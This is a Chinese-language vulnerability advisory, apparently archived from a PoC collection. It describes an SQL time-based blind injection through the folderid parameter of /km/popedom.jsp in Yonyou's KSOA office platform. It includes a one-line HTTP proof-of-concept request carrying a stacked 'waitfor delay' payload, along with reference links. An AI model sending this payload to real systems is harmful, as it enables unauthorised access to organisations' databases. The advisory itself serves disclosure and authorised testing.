---
title: 用友时空KSOA /km/popedom.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友时空KSOA
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/agxsrcYuwwvXGRxjCxMcjNQY-CWonDM2zVrfXEji7jANePj7OUpexeBg8nHjZ70hyU-h-GyPlf6PFEjgRUiEQrCopLQQecVD_rDo_w
references:
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-3512
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://cn-sec.com/archives/3005447.html
- https://www.cnblogs.com/fengzun/articles/18335753
- https://www.ddpoc.com/poc/DVB-2023-4909.html
---

# 用友时空KSOA /km/popedom.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/agxsrcYuwwvXGRxjCxMcjNQY-CWonDM2zVrfXEji7jANePj7OUpexeBg8nHjZ70hyU-h-GyPlf6PFEjgRUiEQrCopLQQecVD_rDo_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友时空KSOA
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

用友时空KSOA（Knowledge System of OA）是用友网络科技股份有限公司推出的大型协同管理平台，是面向集团型企业和政府组织的综合办公自动化系统。该产品采用J2EE架构设计，涵盖知识管理、流程管理、协同办公、信息发布等核心业务模块，支持多组织、多账簿、多币种的复杂业务场景，广泛应用于制造、能源、交通、金融等国民经济重点行业。用友时空KSOA /km/popedom.jsp 接口存在SQL时间盲注漏洞，攻击者可通过 folderid 参数注入恶意 SQL 语句，利用 waitfor delay 命令造成延时响应，从而获取数据库敏感信息。

## PoC

```http
GET /km/popedom.jsp?folderid=1'%3Bwaitfor+delay+'0%3a0%3a0'--+ HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友时空ksoa-km-popedom-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友时空ksoa-km-popedom-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-3512
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://cn-sec.com/archives/3005447.html
- https://www.cnblogs.com/fengzun/articles/18335753
- https://www.ddpoc.com/poc/DVB-2023-4909.html
